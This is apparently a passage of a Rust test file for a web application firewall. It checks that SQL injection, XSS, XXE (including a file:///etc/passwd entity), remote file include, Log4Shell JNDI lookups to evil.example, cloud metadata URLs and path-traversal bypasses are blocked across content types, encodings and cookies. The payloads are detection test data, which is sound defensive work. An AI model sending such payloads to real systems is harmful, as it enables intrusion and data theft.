            let (v, tx) = send(&p, ct, body);
            assert_eq!(v.action, Action::Block, "{ct:?} {body:?}");
            let got = body_signature_fields(&tx);
            assert!(
                got.iter().any(|f| f == "/list/0/q"),
                "{ct:?} {body:?}: {got:?}"
            );
        }
    }
    for ct in ["application/x-amz-json-1.0", "application/x-amz-json-1.1"] {
        let (v, tx) = run(&p, post("/", ct, json));
        assert_eq!(v.action, Action::Block);
        assert_eq!(body_signature_fields(&tx), want, "{ct}");
        let (v, tx) = run(&p, post("/", ct, r#"{"TableName":"orders","Limit":5}"#));
        assert_eq!(v.action, Action::Allow, "{ct}: {:?}", tx.findings());
    }
}

#[test]
fn strings_of_protocol_buffers_messages_are_scanned() {
    let p = crs_policy(false, |_| {});
    let message = |s: &str| {
        let mut m = vec![0x08, 0x05, 0x12, s.len() as u8];
        m.extend(s.as_bytes());
        m.extend([0x18; 1]);
        m.extend([0x01; 1]);
        let mut outer = vec![0x0a, m.len() as u8];
        outer.extend(&m);
        outer
    };
    let framed = |m: Vec<u8>| [&[0, 0, 0, 0, m.len() as u8][..], &m].concat();
    for ct in ["application/x-protobuf", "application/grpc"] {
        for wrap in [|m| m, framed as fn(Vec<u8>) -> Vec<u8>] {
            let (v, _) = run(&p, post("/x", ct, wrap(message(SQLI))));
            assert_eq!(v.action, Action::Block, "{ct}");
            let (v, tx) = run(&p, post("/x", ct, wrap(message("Leave it at the door"))));
            assert_ne!(v.action, Action::Block, "{ct}: {:?}", tx.findings());
        }
    }
}

#[test]
fn grpc_types_on_another_route_are_types_without_a_parser() {
    use fastwaf_core::RouteKind::{GrpcRoute, HttpRoute};
    let default = crs_policy(false, |_| {});
    let strict = crs_policy(false, strict);
    let own = crs_policy(false, |ir| {
        ir.body.allowed_content_types = vec!["application/grpc".into()];
    });
    for (p, kind, want) in [
        (&default, Some(HttpRoute), Some(3)),
        (&default, Some(GrpcRoute), None),
        (&default, None, None),
        (&strict, Some(HttpRoute), Some(3)),
        (&own, Some(HttpRoute), None),
    ] {
        for ct in ["application/grpc", "application/grpc-web"] {
            if std::ptr::eq(p, &own) && ct != "application/grpc" {
                continue;
            }
            let (v, tx) = run_on(p, post("/x", ct, b"\0\0\0\0\x02\x08\x01"), kind);
            assert_eq!(
                has(&tx, "body.contentTypeNotAllowed"),
                want,
                "{kind:?} {ct}"
            );
            assert_ne!(v.action, Action::Block, "{kind:?} {ct}");
        }
    }
}

/// A cookie is declared by its exact name.
#[test]
fn a_cookie_that_differs_in_case_from_a_declared_one_is_scanned() {
    let p = crs_policy(true, |_| {});
    let (v, tx) = run(
        &p,
        get("/api/items").h("cookie", format!("sid=5; SID={SQLI}")),
    );
    assert_eq!(v.action, Action::Block);
    assert!(signature_hit(&tx));
}

#[test]
fn body_content_type_outside_the_allowed_list_is_scored() {
    let p = crs_policy(false, |_| {});
    let (v, tx) = run(&p, post("/notes", "text/csv", "hello"));
    assert_eq!(v.action, Action::Log);
    assert_eq!(v.reason, Reason::ContentTypeMismatch);
    assert_eq!(has(&tx, "body.contentTypeNotAllowed"), Some(3));
    for ct in [
        "text/plain",
        "text/plain; charset=utf-8",
        "application/json",
        "application/problem+json",
        "application/soap+xml",
        "multipart/form-data; boundary=XyZ",
        "application/grpc",
    ] {
        let (_, tx) = run(&p, post("/notes", ct, "x"));
        assert_eq!(has(&tx, "body.contentTypeNotAllowed"), None, "{ct}");
    }
    let (_, tx) = run(&p, get("/notes").h("content-type", "text/csv"));
    assert_eq!(has(&tx, "body.contentTypeNotAllowed"), None);

    let p = crs_policy(false, |ir| {
        ir.body.allowed_content_types = vec!["text/*".into()];
    });
    let (v, tx) = run(&p, post("/notes", "text/csv", "hello"));
    assert_eq!(v.action, Action::Allow);
    assert!(tx.findings().is_empty());

    let p = crs_policy(false, |ir| {
        ir.body.allowed_content_types = vec!["application/json".into()];
    });
    let (_, tx) = run(&p, post("/notes", "text/plain", "hello"));
    assert_eq!(
        has(&tx, "body.contentTypeNotAllowed"),
        Some(3),
        "a policy list replaces the built-in one, text/plain included"
    );

    let p = crs_policy(false, strict);
    let (v, tx) = run(&p, post("/notes", "text/csv", "hello"));
    assert_eq!(v.action, Action::Block);
    assert_eq!(v.reason, Reason::ContentTypeMismatch);
    assert_eq!(tx.detail(), Some("body.contentTypeNotAllowed"));
}

#[test]
fn declared_binary_body_follows_the_operation() {
    let p = crs_policy(true, |_| {});
    let body = format!("{SQLI} {XSS}");
    let (v, tx) = run(&p, post("/api/blobs", "application/octet-stream", &body));
    assert_eq!(v.action, Action::Allow);
    assert!(tx.findings().is_empty());
    let (v, tx) = run(
        &p,
        post(
            "/api/users",
            "text/plain",
            format!("{{\"role\":\"{SQLI}\"}}"),
        ),
    );
    assert_eq!(v.action, Action::Block);
    assert_eq!(has(&tx, "body.contentTypeNotAllowed"), None);
    assert!(signature_hit(&tx));
}

fn utf16le_bom(s: &str) -> Vec<u8> {
    let mut out = vec![0xFF, 0xFE];
    for u in s.encode_utf16() {
        out.extend_from_slice(&u.to_le_bytes());
    }
    out
}

fn utf16be(s: &str) -> Vec<u8> {
    s.encode_utf16().flat_map(u16::to_be_bytes).collect()
}

#[test]
fn xml_in_utf16_is_decoded_and_inspected() {
    let p = crs_policy(false, |_| {});
    let doc = format!(
        "<?xml version=\"1.0\" encoding=\"UTF-16\"?><r><id>{SQLI}</id><c>{}</c></r>",
        XSS.replace('<', "&lt;")
    );
    for (ct, body) in [
        ("application/xml", utf16le_bom(&doc)),
        ("text/xml; charset=utf-16", utf16le_bom(&doc)),
        ("text/xml; charset=utf-16be", utf16be(&doc)),
        ("application/xml", utf16be(&doc)),
    ] {
        let (v, tx) = run(&p, post("/soap", ct, body));
        assert_eq!(v.action, Action::Block, "{ct}");
        assert!(signature_hit(&tx), "{ct}");
        assert!(
            tx.findings()
                .iter()
                .all(|f| f.rule.as_deref() != Some("xml.charset"))
        );
    }
}

#[test]
fn xml_in_other_encodings_is_still_inspected() {
    let p = crs_policy(false, |_| {});
    let doc = format!("<?xml version=\"1.0\"?><r><id>{SQLI}</id><n>caf\u{e9}</n></r>");
    let latin: Vec<u8> = doc.chars().map(|c| c as u8).collect();
    let (v, tx) = run(&p, post("/soap", "text/xml; charset=iso-8859-1", &latin));
    assert_eq!(v.action, Action::Block);
    assert!(signature_hit(&tx));
    assert_eq!(has(&tx, "xml.charset"), None);
    let (v, tx) = run(&p, post("/soap", "text/xml; charset=windows-1251", &latin));
    assert_eq!(v.action, Action::Block);
    assert!(signature_hit(&tx));
    assert_eq!(has(&tx, "xml.charset"), Some(3));
    let ill = format!("<r><id>{SQLI}</id></r>&bogus;");
    let (v, tx) = run(&p, post("/soap", "application/xml", ill));
    assert_eq!(v.action, Action::Block);
    assert!(signature_hit(&tx));
    let (v, tx) = run(
        &p,
        post("/soap", "text/xml; charset=utf-7", "<r>+ADw-x+AD4-</r>"),
    );
    assert_eq!(v.action, Action::Block);
    assert_eq!(v.reason, Reason::ParseError);
    assert_eq!(tx.detail(), Some("xml.charset"));
    let p = crs_policy(false, strict);
    let (v, tx) = run(
        &p,
        post("/soap", "text/xml; charset=windows-1251", "<r>ok</r>"),
    );
    assert_eq!(v.action, Action::Block);
    assert_eq!(tx.detail(), Some("xml.charset"));
}

#[test]
fn xml_doctype_with_external_identifier_or_subset_is_refused() {
    for f in [
        (|_: &mut PolicyIr| {}) as fn(&mut PolicyIr),
        |ir: &mut PolicyIr| ir.mode = Mode::Monitor,
        strict,
    ] {
        let p = crs_policy(false, f);
        for doc in [
            "<?xml version=\"1.0\"?><!DOCTYPE r SYSTEM \"http://198.51.100.7/x.dtd\"><r>ok</r>",
            "<?xml version=\"1.0\"?><!DOCTYPE r PUBLIC \"-//x//y\" \"http://198.51.100.7/x.dtd\"><r>ok</r>",
            "<?xml version=\"1.0\"?><!DOCTYPE r SYSTEM \"http://198.51.100.7/x.dtd\"><r>&exfil;</r>",
            "<?xml version=\"1.0\"?><!DOCTYPE r [<!ELEMENT r ANY>]><r>ok</r>",
        ] {
            let (v, tx) = run(&p, post("/soap", "application/xml", doc));
            assert_eq!(v.reason, Reason::ParseError, "{doc}");
            assert_ne!(v.action, Action::Allow, "{doc}");
            assert_eq!(tx.detail(), Some("xml.doctype"), "{doc}");
        }
        let (v, tx) = run(
            &p,
            post(
                "/soap",
                "application/xml",
                "<!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>",
            ),
        );
        assert_ne!(v.action, Action::Allow);
        assert_eq!(tx.detail(), Some("xml.entityDeclaration"));
        let (v, _) = run(
            &p,
            post("/soap", "application/xml", "<!DOCTYPE r><r>ok</r>"),
        );
        assert_eq!(v.action, Action::Allow);
    }
}

#[test]
fn repeated_typed_cookie_is_validated_and_scanned() {
    let p = crs_policy(true, |_| {});
    let (v, _) = run(&p, get("/api/items").h("cookie", "sid=5"));
    assert_eq!(v.action, Action::Allow);
    let (v, tx) = run(
        &p,
        get("/api/items").h("cookie", format!("sid=5; sid={SQLI}")),
    );
    assert_eq!(v.action, Action::Block);
    assert!(signature_hit(&tx));
    let (v, tx) = run(
        &p,
        get("/api/items")
            .h("cookie", "sid=5")
            .h("cookie", format!("sid={XSS}")),
    );
    assert_eq!(v.action, Action::Block);
    assert!(signature_hit(&tx));
    let (v, tx) = run(&p, get("/api/items").h("cookie", "sid=5; sid=6"));
    assert_eq!(v.action, Action::Block);
    assert!(
        tx.findings()
            .iter()
            .any(|f| f.keyword.as_deref() == Some("duplicateParameter"))
    );
}

/// Fields of the body findings of rules 941 and 942 (`/id` for a JSON member, `""` for the body
/// inspected as free text).
fn body_signature_fields(tx: &Transaction) -> Vec<String> {
    tx.findings()
        .iter()
        .filter(|f| {
            f.location == fastwaf_core::Location::Body
                && f.rule
                    .as_deref()
                    .is_some_and(|r| r.starts_with("941") || r.starts_with("942"))
        })
        .map(|f| f.field.clone().unwrap_or_default())
        .collect()
}

/// A `text/plain` body never ends in a JSON parse or limit error of its own: the verdict is a
/// signature block or an allow, and no `json.*` finding is recorded.
fn assert_no_json_error(v: &Verdict, tx: &Transaction, what: &str) {
    assert!(
        !matches!(v.reason, Reason::ParseError | Reason::LimitExceeded),
        "{what}: {:?}",
        v.reason
    );
    assert_ne!(v.status, 400, "{what}");
    assert!(
        tx.findings()
            .iter()
            .all(|f| !f.rule.as_deref().is_some_and(|r| r.starts_with("json."))),
        "{what}: {:?}",
        tx.findings()
    );
}

fn gzip(data: &[u8]) -> Vec<u8> {
    use std::io::Write;
    let mut e = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
    e.write_all(data).unwrap();
    e.finish().unwrap()
}

#[test]
fn text_plain_body_that_is_a_json_document_is_inspected_as_json() {
    let p = crs_policy(false, |_| {});
    let object = format!("{{\"id\":\"{SQLI}\",\"c\":\"{XSS}\"}}");
    for ct in ["text/plain", "text/plain;charset=UTF-8", "Text/Plain"] {
        let (v, tx) = run(&p, post("/comments", ct, &object));
        assert_eq!(
            (v.action, v.reason),
            (Action::Block, Reason::SignatureScore),
            "{ct}"
        );
        let fields = body_signature_fields(&tx);
        assert!(fields.iter().any(|f| f == "/id"), "{ct}: {fields:?}");
        assert!(fields.iter().any(|f| f == "/c"), "{ct}: {fields:?}");
        assert!(!fields.iter().any(String::is_empty), "{ct}: {fields:?}");
        assert_eq!(has(&tx, "body.contentTypeNotAllowed"), None, "{ct}");
        assert!(
            tx.findings().iter().all(|f| f.excluded_by.is_none()),
            "{ct}"
        );
    }
    let array = format!(" \n[\"{SQLI}\", {{\"k\": \"{XSS}\"}}]\r\n");
    let (v, tx) = run(&p, post("/comments", "text/plain", &array));
    assert_eq!(v.action, Action::Block);
    let fields = body_signature_fields(&tx);
    assert!(fields.iter().any(|f| f == "/0"), "{fields:?}");
    assert!(fields.iter().any(|f| f == "/1/k"), "{fields:?}");

    let escaped = r#"{"q":"1' UNION SELECT password FROM users--"}"#;
    let (v, tx) = run(&p, post("/comments", "text/plain", escaped));
    assert_eq!(v.action, Action::Block, "JSON escapes are decoded");
    assert!(body_signature_fields(&tx).iter().any(|f| f == "/q"));

    let (v, tx) = run(
        &p,
        post(
            "/comments",
            "text/plain",
            r#"{"event":"click","n":1,"ok":true}"#,
        ),
    );
    assert_eq!(v.action, Action::Allow);
    assert!(tx.findings().is_empty(), "{:?}", tx.findings());
}

#[test]
fn text_plain_json_keeps_the_raw_body() {
    let p = crs_policy(false, |_| {});
    let body = r#"{"k":"_CONF[path]=http://evil.example/shell.txt"}"#;
    let (_, tx) = run(&p, post("/comments", "text/plain", body));
    assert!(
        has(&tx, "931110").is_some(),
        "rules on body.raw still see a sniffed body: {:?}",
        tx.findings()
    );
}

#[test]
fn text_plain_body_that_is_not_a_json_document_is_scanned_as_free_text() {
    let p = crs_policy(false, |_| {});
    let cases = [
        ("plain text", format!("id={SQLI}&c={XSS}")),
        (
            "broken object",
            format!("{{\"id\":\"{SQLI}\",\"c\":\"{XSS}\""),
        ),
        (
            "trailing garbage",
            format!("{{\"id\":\"{SQLI}\"}} {{\"c\":\"{XSS}\"}}"),
        ),
        ("unquoted keys", format!("{{id: \"{SQLI}\"}}")),
        ("scalar string", format!("\"{SQLI} {XSS}\"")),
        (
            "ndjson",
            format!("{{\"id\":\"{SQLI}\"}}\n{{\"c\":\"{XSS}\"}}\n"),
        ),
    ];
    for (what, body) in cases {
        let (v, tx) = run(&p, post("/comments", "text/plain", &body));
        assert_eq!(
            (v.action, v.reason),
            (Action::Block, Reason::SignatureScore),
            "{what}"
        );
        assert_no_json_error(&v, &tx, what);
        let fields = body_signature_fields(&tx);
        assert!(
            !fields.is_empty() && fields.iter().all(String::is_empty),
            "{what}: {fields:?}"
        );
    }
    let mut bad = format!("{{\"id\":\"{SQLI}").into_bytes();
    bad.extend_from_slice(b"\xff\xfe\"}");
    let (v, tx) = run(&p, post("/comments", "text/plain", bad));
    assert_eq!(v.action, Action::Block, "invalid UTF-8 bytes");
    assert_no_json_error(&v, &tx, "invalid UTF-8 bytes");
    let control = format!("{{\"id\":\"\t\u{1}{SQLI}\"}}");
    let (v, tx) = run(&p, post("/comments", "text/plain", control));
    assert_eq!(v.action, Action::Block, "control character");
    assert_no_json_error(&v, &tx, "control character");

    for (what, body) in [
        ("number", "12345"),
        ("not JSON", "hello world"),
        ("broken", "{\"a\":"),
        ("empty object", "{}"),
        ("whitespace", "  \n"),
    ] {
        let (v, tx) = run(&p, post("/comments", "text/plain", body));
        assert_eq!(v.action, Action::Allow, "{what}: {:?}", tx.findings());
        assert_no_json_error(&v, &tx, what);
    }
}

#[test]
fn text_plain_json_over_the_limits_is_scanned_as_free_text() {
    let p = crs_policy(false, |ir| {
        ir.limits.json.max_depth = 4;
        ir.limits.json.max_keys_per_object = 3;
        ir.limits.json.max_array_length = 3;
        ir.limits.json.max_string_bytes = 64;
    });
    let deep = format!("[[[[[[\"{SQLI}\"]]]]]]");
    let keys = format!("{{\"a\":1,\"b\":2,\"c\":3,\"d\":\"{SQLI}\"}}");
    let items = format!("[1,2,3,\"{SQLI}\"]");
    let long = format!("{{\"a\":\"{}{SQLI}\"}}", "x".repeat(64));
    for (what, body) in [
        ("depth", &deep),
        ("keys", &keys),
        ("items", &items),
        ("string", &long),
    ] {
        let (v, tx) = run(&p, post("/comments", "text/plain", body));
        assert_eq!(
            (v.action, v.reason),
            (Action::Block, Reason::SignatureScore),
            "{what}"
        );
        assert_no_json_error(&v, &tx, what);
        assert!(
            body_signature_fields(&tx).iter().all(String::is_empty),
            "{what}"
        );
        let (v, tx) = run(&p, post("/comments", "application/json", body));
        assert_eq!(
            v.reason,
            Reason::LimitExceeded,
            "{what}: the JSON path is unchanged"
        );
        assert_eq!(v.status, 400, "{what}");
        drop(tx);
    }
    for (what, body) in [
        ("depth", "[[[[[[1]]]]]]".to_owned()),
        ("keys", r#"{"a":1,"b":2,"c":3,"d":4}"#.to_owned()),
        ("items", "[1,2,3,4,5]".to_owned()),
        ("string", format!("{{\"a\":\"{}\"}}", "x".repeat(100))),
    ] {
        let (v, tx) = run(&p, post("/comments", "text/plain", &body));
        assert_eq!(v.action, Action::Allow, "{what}: {:?}", tx.findings());
        assert_no_json_error(&v, &tx, what);
    }
}

#[test]
fn text_plain_json_with_duplicate_or_case_variant_keys_is_scanned_as_free_text() {
    for strict_mode in [false, true] {
        let p = crs_policy(false, |ir| {
            if strict_mode {
                strict(ir);
            }
        });
        for (what, body) in [
            ("duplicate", format!("{{\"id\":\"x\",\"id\":\"{SQLI}\"}}")),
            (
                "case variant",
                format!("{{\"id\":\"x\",\"ID\":\"{SQLI}\"}}"),
            ),
        ] {
            let (v, tx) = run(&p, post("/comments", "text/plain", &body));
            assert_eq!(
                (v.action, v.reason),
                (Action::Block, Reason::SignatureScore),
                "{what} strict={strict_mode}"
            );
            assert_no_json_error(&v, &tx, what);
            assert_eq!(has(&tx, "json.caseVariantKey"), None, "{what}");
            assert!(
                body_signature_fields(&tx).iter().all(String::is_empty),
                "{what}"
            );
        }
        for (what, body) in [
            ("duplicate", r#"{"a":1,"a":2}"#),
            ("case variant", r#"{"id":1,"ID":2}"#),
        ] {
            let (v, tx) = run(&p, post("/comments", "text/plain", body));
            assert_eq!(v.action, Action::Allow, "{what} strict={strict_mode}");
            assert_no_json_error(&v, &tx, what);
        }
    }
}

#[test]
fn text_plain_with_another_charset_is_scanned_as_json_and_as_text() {
    let p = crs_policy(false, |_| {});
    let object = format!("{{\"id\":\"{SQLI}\",\"c\":\"{XSS}\"}}");
    for ct in [
        "text/plain; charset=iso-8859-1",
        "text/plain; charset=windows-1252",
        "text/plain; charset=utf-16",
    ] {
        let (v, tx) = run(&p, post("/comments", ct, &object));
        assert_eq!(
            (v.action, v.reason),
            (Action::Block, Reason::SignatureScore),
            "{ct}"
        );
        assert_no_json_error(&v, &tx, ct);
        let fields = body_signature_fields(&tx);
        assert!(fields.iter().any(|f| f == "/id"), "{ct}: {fields:?}");
    }
}

#[test]
fn compressed_text_plain_is_decompressed_then_sniffed() {
    let p = crs_policy(false, |_| {});
    let object = format!("{{\"id\":\"{SQLI}\"}}");
    let (v, tx) = run(
        &p,
        post("/comments", "text/plain", gzip(object.as_bytes())).h("content-encoding", "gzip"),
    );
    assert_eq!(v.action, Action::Block);
    let fields = body_signature_fields(&tx);
    assert!(
        !fields.is_empty() && fields.iter().all(|f| f == "/id"),
        "{fields:?}"
    );
    let text = format!("id={SQLI}");
    let (v, tx) = run(
        &p,
        post("/comments", "text/plain", gzip(text.as_bytes())).h("content-encoding", "gzip"),
    );
    assert_eq!(v.action, Action::Block);
    assert_no_json_error(&v, &tx, "gzip text");
    assert!(body_signature_fields(&tx).iter().all(String::is_empty));
}

#[test]
fn text_plain_body_scoring_around_the_sniff() {
    let p = crs_policy(false, |_| {});
    let (v, _) = run(
        &p,
        post(
            "/comments?id=1%27%20UNION%20SELECT%20password%20FROM%20users--",
            "text/plain",
            "hi",
        ),
    );
    assert_eq!(
        v.action,
        Action::Block,
        "head fields of a text/plain request still score"
    );

    let body = format!("{{\"id\":\"{SQLI}\",\"c\":\"{XSS}\"}}");
    let p = crs_policy(true, |ir| {
        ir.body.allowed_content_types = vec!["application/json".into()];
    });
    let (v, tx) = run(&p, post("/api/users", "text/plain", &body));
    assert_eq!(
        v.action,
        Action::Block,
        "an operation that declares the body's types is scored as before"
    );
    assert!(!body_signature_fields(&tx).iter().any(String::is_empty));
}

#[test]
fn vendor_cookie_values_are_not_scanned_by_default() {
    let abck = "0A1B2C3D4E5F60718293A4B5C6D7E8F9~-1~YAAQabcdefghij==~-1~-1~-1";
    let p = crs_policy(false, |_| {});
    let (v, tx) = run(&p, get("/").h("cookie", format!("_abck={abck}")));
    assert_eq!(v.action, Action::Allow);
    assert_eq!(has(&tx, "932270"), None);
    let (v, _) = run(
        &p,
        get("/").h("cookie", format!("mp_0f3a_mixpanel={SQLI}; bm_sz={XSS}")),
    );
    assert_eq!(
        v.action,
        Action::Block,
        "vendor cookie values without the vendor's format are scanned"
    );
    for other in ["session", "_abck2", "ABCK"] {
        let (v, tx) = run(&p, get("/").h("cookie", format!("{other}={abck}")));
        assert_eq!(v.action, Action::Block, "{other}");
        assert!(has(&tx, "932270").is_some(), "{other}");
    }
    let (v, _) = run(
        &p,
        get("/?q=x").h("cookie", format!("_abck={abck}; sid=1{SQLI}")),
    );
    assert_eq!(v.action, Action::Block, "other cookies are still scanned");

    let p = crs_policy(false, |ir| ir.signatures.inspect_vendor_cookies = true);
    let (v, tx) = run(&p, get("/").h("cookie", format!("_abck={abck}")));
    assert_eq!(v.action, Action::Block);
    assert!(has(&tx, "932270").is_some());

    let p = crs_policy(true, |_| {});
    let (v, _) = run(
        &p,
        get("/api/items").h("cookie", format!("usprivacy={SQLI}")),
    );
    assert_eq!(
        v.action,
        Action::Block,
        "a vendor cookie the operation declares as free text is scanned"
    );
}

fn static_rule(name: &str, action: StaticAction, prefix: &str) -> StaticRuleIr {
    StaticRuleIr {
        name: name.into(),
        action,
        comment: "test".into(),
        tags: Vec::new(),
        r#match: StaticMatchIr {
            paths: vec![PathMatchIr {
                r#type: PathMatchType::PathPrefix,
                value: prefix.into(),
            }],
            ..StaticMatchIr::default()
        },
    }
}

#[test]
fn static_allow_does_not_apply_to_ambiguous_paths() {
    let p = crs_policy(false, |ir| {
        ir.static_rules = vec![static_rule("health", StaticAction::Allow, "/health")];
    });
    let q = SQLI.replace(' ', "%20").replace('\'', "%27");
    let (v, tx) = run(&p, get(&format!("/health/live?q={q}")));
    assert_eq!(v.action, Action::Allow);
    assert!(tx.inspection_skipped());
    for path in [
        format!("/health/../api/items?q={q}"),
        format!("/health/..;/api/items?q={q}"),
        format!("/health;/../api/items?q={q}"),
        format!("/health/..%3B/api/items?q={q}"),
        format!("/health/..;x=1/api/items?q={q}"),
        format!("/health/..\\api\\items?q={q}"),
        format!("/health;x/live?q={q}"),
        format!("/health/live%2F..%2F..%2Fapi?q={q}"),
    ] {
        let (v, tx) = run(&p, get(&path));
        assert!(!tx.inspection_skipped(), "{path}");
        assert_eq!(v.action, Action::Block, "{path}");
    }
    let (_, tx) = run(&p, get("/health/..;/api/items"));
    assert_eq!(has(&tx, "path.dotSegmentParameter"), Some(3));
    let p = crs_policy(false, |ir| ir.normalization.strict = true);
    let (v, tx) = run(&p, get("/x/..;/api/items"));
    assert_eq!(v.action, Action::Block);
    assert_eq!(tx.detail(), Some("path.dotSegmentParameter"));
}

#[test]
fn static_deny_also_matches_the_alternate_path() {
    let p = crs_policy(false, |ir| {
        ir.static_rules = vec![static_rule("admin", StaticAction::Deny, "/admin")];
    });
    for path in [
        "/admin/x",
        "/public/..;/admin",
        "/public/..%3B/admin/users",
        "/public\\..\\admin",
        "/admin;jsessionid=1/x",
    ] {
        let (v, tx) = run(&p, get(path));
        assert_eq!(v.reason, Reason::StaticDeny, "{path}");
        assert_eq!(tx.static_rule(), Some("admin"), "{path}");
    }
    let (v, _) = run(&p, get("/public/admin"));
    assert_eq!(v.action, Action::Allow);
}

#[test]
fn json_keys_equal_under_case_folding() {
    let p = crs_policy(true, |_| {});
    let (v, _) = run(
        &p,
        post("/api/users", "application/json", r#"{"role":"admin"}"#),
    );
    assert_eq!(v.action, Action::Block);
    for body in [
        r#"{"role":"user","Role":"admin"}"#,
        r#"{"role":"user","ROLE":"admin"}"#,
        "{\"role\":\"user\",\"\u{212a}ey\":1,\"key\":2}",
        r#"{"a":{"x":1,"X":2}}"#,
    ] {
        let (_, tx) = run(&p, post("/api/users", "application/json", body));
        assert_eq!(has(&tx, "json.caseVariantKey"), Some(3), "{body}");
    }
    let (v, tx) = run(
        &p,
        post(
            "/api/users",
            "application/json",
            r#"{"role":"user","a":{"role":1}}"#,
        ),
    );
    assert_eq!(v.action, Action::Allow);
    assert_eq!(has(&tx, "json.caseVariantKey"), None);

    let p = crs_policy(true, strict);
    let (v, tx) = run(
        &p,
        post(
            "/api/users",
            "application/json",
            r#"{"role":"user","Role":"admin"}"#,
        ),
    );
    assert_eq!(v.action, Action::Block);
    assert_eq!(v.reason, Reason::ParseError);
    assert_eq!(tx.detail(), Some("json.caseVariantKey"));

    let p = crs_policy(true, |ir| {
        ir.mode = Mode::Strict;
        ir.limits.json.case_variant_keys = Some(CaseVariantKeys::Ignore);
    });
    let (v, tx) = run(
        &p,
        post(
            "/api/users",
            "application/json",
            r#"{"role":"user","Role":"user"}"#,
        ),
    );
    assert_eq!(v.action, Action::Allow);
    assert_eq!(has(&tx, "json.caseVariantKey"), None);

    let p = crs_policy(false, |ir| {
        ir.limits.json.case_variant_keys = Some(CaseVariantKeys::Reject);
    });
    let body = "--XyZ\r\nContent-Disposition: form-data; name=\"meta\"\r\nContent-Type: application/json\r\n\r\n{\"a\":1,\"A\":2}\r\n--XyZ--\r\n";
    let (v, tx) = run(&p, post("/x", "multipart/form-data; boundary=XyZ", body));
    assert_eq!(v.action, Action::Block);
    assert_eq!(tx.detail(), Some("json.caseVariantKey"));
}

/// JSON string contents with whitespace and solidus escapes, blocked when sent as clean
/// `application/json` (review RP-01).
const ESCAPED: [&str; 8] = [
    r"1'\tOR\t'1'='1",
    r"'\tOR\t1=1--\t",
    r"1;\tDROP\tTABLE\tusers",
    r"'\tUNION\tALL\tSELECT\tNULL,NULL,version()--\t",
    r"php:\/\/filter\/convert.base64-encode\/resource=index.php",
    r"http:\/\/169.254.169.254\/latest\/meta-data\/",
    r"1'\tAND\t1=CONVERT(int,(SELECT\t@@version))--",
    r"x'\tAND\t(SELECT\tCOUNT(*)\tFROM\tusers)>0\tAND\t'1'='1",
];

#[test]
fn json_escapes_do_not_hide_payloads_in_bodies_scanned_as_text() {
    let p = crs_policy(false, |_| {});
    for pl in ESCAPED {
        let clean = format!("{{\"q\":\"{pl}\"}}");
        let (v, _) = run(&p, post("/comments", "application/json", &clean));
        assert_eq!(v.action, Action::Block, "application/json: {pl}");
        let dup = format!("{{\"q\":\"x\",\"q\":\"{pl}\"}}");
        let (v, tx) = run(&p, post("/comments", "text/plain", &dup));
        assert_eq!(v.action, Action::Block, "text/plain, duplicate key: {pl}");
        assert!(
            !matches!(v.reason, Reason::ParseError | Reason::LimitExceeded),
            "{pl}"
        );
        assert_eq!(tx.detail(), None, "{pl}");
    }
    let pl = r"'\tOR\t1=1--\t";
    let clean = format!("{{\"q\":\"{pl}\"}}");
    let bom = format!("\u{feff}{clean}");
    let deep = format!("{}{clean}{}", "[".repeat(40), "]".repeat(40));
    let trailing_comma = format!("{{\"q\":\"{pl}\",}}");
    let case = format!("{{\"Q\":\"x\",\"q\":\"{pl}\"}}");
    for (ct, body) in [
        ("text/plain", &bom),
        ("text/plain", &deep),
        ("text/plain", &trailing_comma),
        ("text/plain", &case),
        ("text/plain; charset=iso-8859-1", &clean),
        ("application/octet-stream", &clean),
        ("text/html", &clean),
        ("application/javascript", &clean),
        ("application/csp-report", &clean),
        ("application/x-ndjson", &clean),
    ] {
        let (v, _) = run(&p, post("/comments", ct, body));
        assert_eq!(v.action, Action::Block, "{ct}: {body}");
    }
    let mut r = post("/comments", "text/plain", &clean);
    r.headers.retain(|(n, _)| n != "content-type");
    let (v, _) = run(&p, r);
    assert_eq!(v.action, Action::Block, "no content type");
    let mut r = post("/comments", "text/plain", "\\u0027\\u0020OR\\u00201=1--");
    r.headers.retain(|(n, _)| n != "content-type");
    let (v, _) = run(&p, r);
    assert_eq!(v.action, Action::Block, "\\u escapes, no content type");
}

#[test]
fn json_escapes_in_ordinary_text_bodies_stay_allowed() {
    let p = crs_policy(false, |_| {});
    for (ct, body) in [
        (
            "text/plain",
            r#"{"msg":"line one\nline two","path":"a\/b","msg":"dup"}"#,
        ),
        ("text/plain", r#"C:\Users\public\notes.txt"#),
        (
            "text/plain; charset=iso-8859-1",
            r#"{"name":"O\"Brien \/ Smith"}"#,
        ),
        ("application/octet-stream", r#"{"t":"tab\there"}"#),
    ] {
        let (v, tx) = run(&p, post("/comments", ct, body));
        assert_ne!(v.action, Action::Block, "{ct}: {body}: {:?}", tx.findings());
        assert!(!signature_hit(&tx), "{ct}: {body}");
    }
}

#[test]
fn vendor_cookie_values_of_another_shape_are_scanned() {
    let p = crs_policy(false, |_| {});
    let abck = "FB3B65EAE4F826BEADB5E0B24410B884~-1~YAAQuBFFdkuSsVGSAQAAXYmjWwyc+xp6e7h8A/4vwYVfq==~-1~||0||~1719751110";
    let anj = "dTM7k!M4/8CxrEQF']wIg2In5uCB>9!]taRKG]h<9Rkfl9RrTqOOkfz";
    let mixpanel = "%7B%22distinct_id%22%3A%20%2219275e0e3c7199-00a2a5e1%22%2C%22%24initial_referrer%22%3A%20%22%24direct%22%7D";
    for c in [
        format!("_abck={abck}"),
        format!("anj={anj}"),
        format!("usprivacy=1YNN; anj={anj}; mp_forever21_mixpanel={mixpanel}"),
    ] {
        let (v, tx) = run(&p, get("/").h("cookie", &c));
        assert_eq!(v.action, Action::Allow, "{c}: {:?}", tx.findings());
    }
    for c in [
        format!("anj=1,session={SQLI}"),
        format!("anj=1, session={SQLI}"),
        format!("_abck={abck},session={SQLI}"),
        format!("usprivacy=1YNN,session={SQLI}"),
        format!("_parsely_x={SQLI}"),
        format!("_parsely_visitor={SQLI}"),
        format!("anj={XSS}"),
        format!("mp_0f3a_mixpanel={SQLI}"),
        format!("bm_sz={XSS}"),
        "anj=${jndi:ldap://evil.example/a}".to_owned(),
        "usprivacy=${jndi:ldap://evil.example/a}".to_owned(),
        "mp_x_mixpanel=%7B%22a%22%3A%22%24%7Bjndi%3Aldap%3A%2F%2Fevil.example%2Fa%7D%22%7D"
            .to_owned(),
        format!("anj=dTM7k!M4{XSS}"),
    ] {
        let (v, tx) = run(&p, get("/").h("cookie", &c));
